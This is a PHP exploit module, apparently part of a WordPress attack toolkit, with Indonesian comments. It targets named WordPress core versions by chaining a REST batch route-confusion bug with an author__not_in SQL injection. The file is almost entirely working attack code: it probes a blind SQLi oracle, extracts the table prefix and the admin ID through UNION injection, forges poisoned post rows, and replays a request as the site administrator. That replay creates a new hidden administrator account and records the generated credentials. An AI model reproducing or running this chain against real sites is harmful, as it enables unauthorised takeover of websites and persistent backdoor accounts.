<?php
/**
 * bbhx — mod-wp2shell
 * modul unauth: WP2Shell — core WordPress 6.9.0-6.9.4 & 7.0.0-7.0.1
 * CVE-2026-63030 (REST batch route confusion) + CVE-2026-60137 (SQLi author__not_in)
 *
 * Port dari Metasploit modules/exploits/multi/http/wp_batch_desync_rce.rb ke PHP murni.
 *
 * Rantai:
 *   1. POST /batch/v1 (atau ?rest_route=/batch/v1) — deteksi endpoint.
 *   2. Outer batch: req index 1 (POST /wp/v2/posts, body.requests = inner batch) ke-desync
 *      ke handler /batch/v1 -> inner GET (yang dilarang schema batch) lolos.
 *   3. Inner batch: req index 1 (GET /wp/v2/widgets?author_exclude=<SQL>) ke-desync ke
 *      handler posts collection -> scalar author_exclude masuk mentah ke author__not_in.
 *   4. UNION ALL 23 kolom (schema wp_posts) -> WP bikin WP_Post + priming object cache
 *      in-request. Query scalar (prefix, admin id, oembed cache id) diambil lewat
 *      forged row post_title = concat(marker, hex(value)).
 *   5. Forge 7 row: changeset future + 2 pasang parent cycle. Customizer publish changeset
 *      dengan user_id admin asli -> wp_set_current_user(admin) -> nav item update ->
 *      cycle kedua transisi status=parse post_type=request -> do_action('parse_request')
 *      -> rest_api_loaded() replay /batch/v1 sebagai admin -> POST /wp/v2/users (tail)
 *      bikin administrator baru.
 *   6. Acquire login pake akun itu lalu plugin zip / editor.
 *
 * Syarat: MySQL/MariaDB (query pake information_schema, @var, IF(), 0x hex literal),
 *         object cache in-request (bukan persistent object cache), REST batch terbuka,
 *         ada minimal 1 post/page published buat oEmbed lokal.
 *
 * Catatan jujur:
 *   - Bikin artefak permanen: 4 post oembed_cache + 1 customize_changeset + 1 akun admin.
 *   - Versi di luar rentang: modul tidak dipanggil (acquire cek versi dulu).
 *   - Kalau respons 201 tidak kebaca (die() di re-entry), konfirmasi lewat wp-login.
 */

if (!defined('W2S_POST_DATE')) define('W2S_POST_DATE', '2020-01-01 00:00:00');
if (!defined('W2S_FAKE_ID_BASE')) define('W2S_FAKE_ID_BASE', 1800000000);
if (!defined('W2S_EMBED_WIDTH')) define('W2S_EMBED_WIDTH', '500');
if (!defined('W2S_EMBED_HEIGHT')) define('W2S_EMBED_HEIGHT', '750');
if (!defined('W2S_EMBED_ATTRS')) define('W2S_EMBED_ATTRS', 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}');

// ------------------------------------------------------------------ versi & helper
function w2s_norm_version($v) {
    $v = trim((string) $v);
    if (preg_match('/^\d+\.\d+$/', $v)) $v .= '.0';
    return $v;
}

/** WordPress core yang kena chain RCE wp2shell (6.9.0-6.9.4, 7.0.0-7.0.1) */
function w2s_version_affected($v) {
    $v = w2s_norm_version($v);
    if ($v === '') return false;
    if (version_compare($v, '6.9.0', '>=') && version_compare($v, '6.9.4', '<=')) return true;
    return (version_compare($v, '7.0.0', '>=') && version_compare($v, '7.0.1', '<='));
}

/** SQLi author__not_in doang (6.8.0-6.8.5), belum bisa RCE tanpa batch desync */
function w2s_version_sqli_only($v) {
    $v = w2s_norm_version($v);
    if ($v === '') return false;
    return (version_compare($v, '6.8.0', '>=') && version_compare($v, '6.8.5', '<='));
}

/** percent-encode SEMUA byte di luar unreserved RFC 3986 (termasuk newline & slash) */
function w2s_uri_encode($str) {
    return preg_replace_callback('/[^A-Za-z0-9_.\-~]/', function ($m) {
        return sprintf('%%%02X', ord($m[0]));
    }, (string) $str);
}

function w2s_sql_hex($s) {
    $s = (string) $s;
    if ($s === '') return "''";
    return '0x' . bin2hex($s);
}

function w2s_uuid() {
    $d = random_bytes(16);
    $d[6] = chr((ord($d[6]) & 0x0f) | 0x40);
    $d[8] = chr((ord($d[8]) & 0x3f) | 0x80);
    return vsprintf('%s%s-%s-%s-%s-%s%s%s', str_split(bin2hex($d), 4));
}

function w2s_embed_shortcode($url) {
    return '[embed width="' . W2S_EMBED_WIDTH . '" height="' . W2S_EMBED_HEIGHT . '"]' . $url . '[/embed]';
}

function w2s_oembed_cache_key($url) {
    return md5($url . W2S_EMBED_ATTRS);
}

// ------------------------------------------------------------------ payload REST batch
function w2s_desync_primer() {
    return ['method' => 'POST', 'path' => '///'];
}

/** bungkus inner batch supaya lewat handler batch lewat route confusion (outer desync) */
function w2s_outer_batch(array $innerRequests) {
    return ['requests' => [
        w2s_desync_primer(),
        ['method' => 'POST', 'path' => '/wp/v2/posts', 'body' => ['requests' => $innerRequests]],
        ['method' => 'POST', 'path' => '/batch/v1', 'body' => ['requests' => []]],
    ]];
}

/** inner batch: widgets carrier (author_exclude scalar SQL) di-desync ke posts handler */
function w2s_union_payload($sqli, $tailRequests = null) {
    $inner = [
        w2s_desync_primer(),
        ['method' => 'GET', 'path' => '/wp/v2/widgets?author_exclude=' . w2s_uri_encode($sqli) . '&per_page=500&orderby=none'],
        ['method' => 'GET', 'path' => '/wp/v2/posts'],
        ['method' => 'GET', 'path' => '/wp/v2/categories'],
    ];
    if ($tailRequests !== null) {
        foreach ($tailRequests as $t) $inner[] = $t;
        $inner[] = ['method' => 'POST', 'path' => '/wp/v2/users', 'body' => new stdClass()];
    }
    return w2s_outer_batch($inner);
}

function w2s_blind_payload($sqli) {
    return w2s_outer_batch([
        w2s_desync_primer(),
        ['method' => 'GET', 'path' => '/wp/v2/users?author_exclude=' . w2s_uri_encode($sqli)],
        ['method' => 'GET', 'path' => '/wp/v2/posts'],
        ['method' => 'GET', 'path' => '/wp/v2/categories'],
    ]);
}

// ------------------------------------------------------------------ row SQL (23 kolom wp_posts)
/** satu SELECT clause 23 kolom sesuai urutan fisik wp_posts */
function w2s_sql_post_row($rowId, array $opts = []) {
    $content = (string) ($opts['content'] ?? '');
    $title = $opts['title'] ?? bin2hex(random_bytes(4));
    $status = $opts['status'] ?? 'publish';
    $slug = $opts['slug'] ?? ('r' . bin2hex(random_bytes(2)));
    $parent = $opts['parent'] ?? 0;
    $postType = $opts['post_type'] ?? 'post';
    $author = $opts['author'] ?? 1;
    $date = "'" . W2S_POST_DATE . "'";
    $cols = [
        (string) $rowId, (string) $author, $date, $date,
        w2s_sql_hex($content), w2s_sql_hex($title), "''", w2s_sql_hex($status),
        "'closed'", "'closed'", "''", w2s_sql_hex($slug), "''", "''",
        $date, $date, "''", (string) $parent, "''",
        '0', w2s_sql_hex($postType), "''", '0',
    ];
    return 'SELECT ' . implode(',', $cols);
}

/** satu row palsu yang post_title-nya berisi ekspresi SQL (buat UNION extract) */
function w2s_forge_scalar_row($titleExpr) {
    $date = "'" . W2S_POST_DATE . "'";
    $slug = w2s_sql_hex('u' . bin2hex(random_bytes(2)));
    $cols = [
        '99999999', '1', $date, $date, "''",
        $titleExpr, "''", "'publish'", "'closed'", "'closed'", "''",
        $slug, "''", "''",
        $date, $date, "''", '0', "''", '0',
        "'post'", "''", '0',
    ];
    return 'SELECT ' . implode(',', $cols);
}

function w2s_build_changeset($navItemId, $innerId, $adminId) {
    $settings = [
        'nav_menu_item[' . $navItemId . ']' => [
            'value' => [
                'object_id' => $innerId,
                'object' => 'post',
                'menu_item_parent' => 0,
                'position' => 1,
                'type' => 'post_type',
                'title' => '',
                'url' => '',
                'description' => '',
                'attr_title' => '',
                'target' => '',
                'classes' => '',
                'xfn' => '',
                'status' => 'publish',
                'nav_menu_term_id' => 0,
                '_invalid' => false,
            ],
            'type' => 'nav_menu_item',
            'user_id' => (int) $adminId,
        ],
    ];
    return json_encode($settings);
}

/** 7 row forged: trigger embed, changeset, outer loop, oembed target, nav item, reentry, inner loop */
function w2s_build_poison_rows(array $g, $changesetJson, $embedUrl) {
    $oembedExpr = 'IF((@_wp2s:=IFNULL(@_wp2s,0)+1)=1,' . $g['oembed_id'] . ',2000000000)';
    $rows = [
        w2s_sql_post_row(0, ['content' => w2s_embed_shortcode($embedUrl)]),
        w2s_sql_post_row($g['changeset_id'], ['content' => $changesetJson, 'status' => 'future', 'slug' => w2s_uuid(), 'parent' => $g['outer_id'], 'post_type' => 'customize_changeset']),
        w2s_sql_post_row($g['outer_id'], ['status' => 'draft', 'parent' => $g['changeset_id']]),
        w2s_sql_post_row($oembedExpr, ['parent' => $g['changeset_id']]),
        w2s_sql_post_row($g['navitem_id'], ['post_type' => 'nav_menu_item']),
        w2s_sql_post_row($g['reentry_id'], ['status' => 'parse', 'parent' => $g['inner_id'], 'post_type' => 'request']),
        w2s_sql_post_row($g['inner_id'], ['status' => 'draft', 'parent' => $g['reentry_id']]),
    ];
    return implode(' UNION ALL ', $rows);
}

// ------------------------------------------------------------------ transport
function w2s_post_batch(Http $h, array $ep, array $payload, $timeout = null) {
    $old = $h->timeout;
    if ($timeout !== null) $h->timeout = max($old, (int) $timeout);
    $r = $h->request($ep['url'], json_encode($payload), null, ['Content-Type: application/json', 'Accept: application/json']);
    $h->timeout = $old;
    if ($r['code'] === 0) dbg('w2s: batch gagal: ' . ($r['error'] ?? '?'));
    return $r;
}

function w2s_batch_ok($r) {
    $j = json_decode((string) ($r['body'] ?? ''), true);
    return is_array($j) && isset($j['responses']) && is_array($j['responses']);
}

/** return ['url'=>..., 'pretty'=>bool] atau null */
function w2s_negotiate(Http $h) {
    $cands = [
        ['url' => $h->u('/wp-json/batch/v1'), 'pretty' => true],
        ['url' => $h->u('/?rest_route=/batch/v1'), 'pretty' => false],
    ];
    foreach ($cands as $ep) {
        $r = w2s_post_batch($h, $ep, ['requests' => []]);
        if (w2s_batch_ok($r)) return $ep;
    }
    return null;
}

/** inner batch responses (outer responses[1].body.responses) atau null */
function w2s_nested_responses($res) {
    $j = json_decode((string) ($res['body'] ?? ''), true);
    if (!is_array($j) || !isset($j['responses']) || !is_array($j['responses'])) return null;
    $nested = $j['responses'][1]['body'] ?? null;
    if (!is_array($nested) || !isset($nested['responses']) || !is_array($nested['responses'])) return null;
    return $nested['responses'];
}

function w2s_union_inject(Http $h, array $ep, $rowsSql, $tailRequests = null, $timeout = null) {
    $sqli = '0) AND 1=0 UNION ALL ' . $rowsSql . str_repeat("\n-- ", 6);
    return w2s_post_batch($h, $ep, w2s_union_payload($sqli, $tailRequests), $timeout);
}

/** ambil output marker dari body respons, decode hex -> string */
function w2s_decode_union($res, $marker) {
    $body = (string) ($res['body'] ?? '');
    $idx = strpos($body, $marker);
    if ($idx === false) return null;
    $after = substr($body, $idx + strlen($marker));
    if (!preg_match('/^[0-9a-fA-F]*/', $after, $m)) return '';
    $hex = $m[0];
    if ($hex === '') return '';
    if (strlen($hex) % 2 !== 0) return null;
    $bin = @hex2bin($hex);
    return $bin === false ? null : $bin;
}

function w2s_extract(Http $h, array $ep, $marker, $query, $timeout = null) {
    $titleExpr = 'concat(0x' . bin2hex($marker) . ',hex(cast((' . $query . ') as char)))';
    $res = w2s_union_inject($h, $ep, w2s_forge_scalar_row($titleExpr), null, $timeout);
    return w2s_decode_union($res, $marker);
}

/** blind oracle: condition true -> posts handler balikin list post (non-empty) */
function w2s_oracle(Http $h, array $ep, $condition) {
    $sqli = '0) AND (' . $condition . ')-- -';
    $res = w2s_post_batch($h, $ep, w2s_blind_payload($sqli));
    $inner = w2s_nested_responses($res);
    if (!is_array($inner)) return null;
    $body = $inner[1]['body'] ?? null;
    return is_array($body) && count($body) > 0;
}

function w2s_rest_get(Http $h, $pretty, $route, array $query = []) {
    if ($pretty) {
        $url = $h->u('/wp-json' . $route . ($query ? '?' . http_build_query($query) : ''));
    } else {
        $url = $h->u('/?rest_route=' . rawurlencode($route) . ($query ? '&' . http_build_query($query) : ''));
    }
    return $h->request($url, null, null, ['Accept: application/json']);
}

function w2s_find_embed_url(Http $h, $pretty) {
    foreach (['posts', 'pages'] as $type) {
        $r = w2s_rest_get($h, $pretty, '/wp/v2/' . $type, ['per_page' => '1', '_fields' => 'link']);
        if ($r['code'] !== 200) continue;
        $j = json_decode((string) $r['body'], true);
        if (is_array($j) && !empty($j[0]['link'])) return $j[0]['link'];
    }
    return null;
}

// ------------------------------------------------------------------ probe (buat recon/vuln)
/**
 * Deteksi pasif/aktif: endpoint batch + blind oracle SQLi.
 * Return ['endpoint'=>url, 'pretty'=>bool, 'oracle_true'=>bool|null, 'oracle_false'=>bool|null, 'sqli'=>bool]
 */
function w2s_probe(Http $h) {
    $info = ['endpoint' => null, 'pretty' => false, 'oracle_true' => null, 'oracle_false' => null, 'sqli' => false];
    $ep = w2s_negotiate($h);
    if (!$ep) return $info;
    $info['endpoint'] = $ep['url'];
    $info['pretty'] = (bool) $ep['pretty'];
    $info['oracle_true'] = w2s_oracle($h, $ep, '1=1');
    $info['oracle_false'] = w2s_oracle($h, $ep, '1=2');
    $info['sqli'] = ($info['oracle_true'] === true && $info['oracle_false'] === false);
    return $info;
}

// ------------------------------------------------------------------ modul utama
/**
 * Coba bikin administrator baru via wp2shell.
 * @param array|null $creds diisi ['user'=>..,'pass'=>..] kalau sukses
 * @return bool true kalau akun admin terkonfirmasi
 */
function try_wp2shell(Http $h, &$creds = null, $knownPatched = false) {
    $ep = w2s_negotiate($h);
    if (!$ep) {
        dbg('wp2shell: REST batch endpoint tidak tersedia');
        return false;
    }
    info('wp2shell: endpoint batch ' . ($ep['pretty'] ? '/wp-json/batch/v1' : '/?rest_route=/batch/v1'));

    $oracleT = w2s_oracle($h, $ep, '1=1');
    $oracleF = w2s_oracle($h, $ep, '1=2');
    if ($oracleT !== true || $oracleF !== false) {
        warn('wp2shell: SQLi oracle tidak terkonfirmasi (1=1 -> ' . var_export($oracleT, true) . ', 1=2 -> ' . var_export($oracleF, true) . '; kemungkinan sudah ditambal / persistent object cache / WAF)');
        return false;
    }
    ok('wp2shell: SQLi author__not_in terkonfirmasi (blind oracle)');

    $marker = bin2hex(random_bytes(16));

    // 1) table prefix
    $tbl = w2s_extract($h, $ep, $marker, "select table_name from information_schema.tables where table_schema=database() and right(table_name,5)=0x7573657273 limit 1");
    $prefix = '';
    if (is_string($tbl) && strlen($tbl) > 5 && substr($tbl, -5) === 'users') {
        $prefix = substr($tbl, 0, -5);
    }
    if ($prefix === '' || !preg_match('/^[A-Za-z0-9_]+$/', $prefix)) {
        warn('wp2shell: gagal baca table prefix (hasil: ' . var_export($tbl, true) . ')');
        return false;
    }
    ok('wp2shell: table prefix = ' . $prefix);

    // 2) admin id
    $adminIdRaw = w2s_extract($h, $ep, $marker,
        "select u.ID from {$prefix}users u inner join {$prefix}usermeta m on u.ID=m.user_id where m.meta_key=0x" . bin2hex($prefix . 'capabilities') . " and m.meta_value like 0x2561646d696e6973747261746f7225 order by u.ID limit 1");
    $adminId = is_string($adminIdRaw) ? (int) trim($adminIdRaw) : 0;
    if ($adminId <= 0) {
        warn('wp2shell: gagal nemu admin user ID (hasil: ' . var_export($adminIdRaw, true) . ')');
        return false;
    }
    ok('wp2shell: admin user ID = ' . $adminId);

    // 3) akun baru (username unik + password random)
    $user = 'wp_svc_' . bin2hex(random_bytes(4));
    $pass = bin2hex(random_bytes(10)) . 'Aa1!';
    $email = $user . '@bbhx.local';
    $cntRaw = w2s_extract($h, $ep, $marker, "select count(1) from {$prefix}users where user_login=" . w2s_sql_hex($user));
    if ($cntRaw !== '0') {
        warn('wp2shell: cek username gagal (count=' . var_export($cntRaw, true) . ')');
        return false;
    }

    // 4) post/page published buat trigger oEmbed lokal
    $embedUrl = w2s_find_embed_url($h, (bool) $ep['pretty']);
    if (!$embedUrl) {
        warn('wp2shell: tidak ada post/page published buat oEmbed trigger');
        return false;
    }
    info('wp2shell: oEmbed trigger post = ' . $embedUrl);

    // 5) seed 4 oembed_cache post (dibikin oleh render [embed])
    $token = bin2hex(random_bytes(6));
    $content = '';
    for ($i = 0; $i < 4; $i++) $content .= w2s_embed_shortcode($embedUrl . '#' . $token . $i);
    $resSeed = w2s_union_inject($h, $ep, w2s_sql_post_row(0, ['content' => $content]));
    if (!is_array(w2s_nested_responses($resSeed))) dbg('wp2shell: seed oembed respons tidak sesuai ekspektasi (lanjut cek id)');

    $cacheIds = [];
    for ($i = 0; $i < 4; $i++) {
        $key = w2s_oembed_cache_key($embedUrl . '#' . $token . $i);
        $val = w2s_extract($h, $ep, $marker, "select ID from {$prefix}posts where post_type=" . w2s_sql_hex('oembed_cache') . ' and post_name=' . w2s_sql_hex($key) . ' limit 1');
        $pid = is_string($val) ? (int) trim($val) : 0;
        if ($pid <= 0) {
            warn('wp2shell: oembed_cache post #' . $i . ' tidak ketemu (persistent object cache? oEmbed lokal gagal?)');
            return false;
        }
        $cacheIds[] = $pid;
    }
    ok('wp2shell: oembed_cache post IDs = ' . implode(', ', $cacheIds));

    // 6) poison graph + replay POST /wp/v2/users sebagai admin
    $base = W2S_FAKE_ID_BASE + random_int(0, 99999999);
    $g = [
        'changeset_id' => $cacheIds[0],
        'oembed_id' => $cacheIds[1],
        'navitem_id' => $cacheIds[2],
        'reentry_id' => $cacheIds[3],
        'outer_id' => $base,
        'inner_id' => $base + 1,
        'admin_id' => $adminId,
    ];
    $changesetJson = w2s_build_changeset($g['navitem_id'], $g['inner_id'], $g['admin_id']);
    $rowsSql = w2s_build_poison_rows($g, $changesetJson, $embedUrl . '#' . $token . '1');
    $userBody = ['username' => $user, 'password' => $pass, 'email' => $email, 'roles' => ['administrator']];
    $tails = [['method' => 'POST', 'path' => '/wp/v2/users', 'body' => $userBody]];

    info('wp2shell: replay POST /wp/v2/users sebagai admin (changeset re-entry)...');
    $res = w2s_union_inject($h, $ep, $rowsSql, $tails, 60);

    $confirmed = false;
    $inner = w2s_nested_responses($res);
    if (is_array($inner)) {
        foreach ($inner as $r) {
            if (is_array($r) && (int) ($r['status'] ?? 0) === 201) { $confirmed = true; break; }
        }
    }
    if (!$confirmed) {
        dbg('wp2shell: respons 201 tidak kebaca; coba konfirmasi via wp-login');
        if (wp_login($h, $user, $pass)) $confirmed = true;
    }
    if (!$confirmed) {
        warn('wp2shell: akun admin ' . $user . ' tidak terkonfirmasi (re-entry gagal / login gagal)');
        return false;
    }

    $creds = ['user' => $user, 'pass' => $pass];
    ok('wp2shell: administrator baru dibuat -> ' . $user . ' : ' . $pass);
    record('wp2shell', [
        'endpoint' => $ep['url'],
        'prefix' => $prefix,
        'admin_id' => $adminId,
        'oembed_ids' => $cacheIds,
        'user' => $user,
        'admin_url' => $h->u('/wp-admin/'),
    ]);
    return true;
}
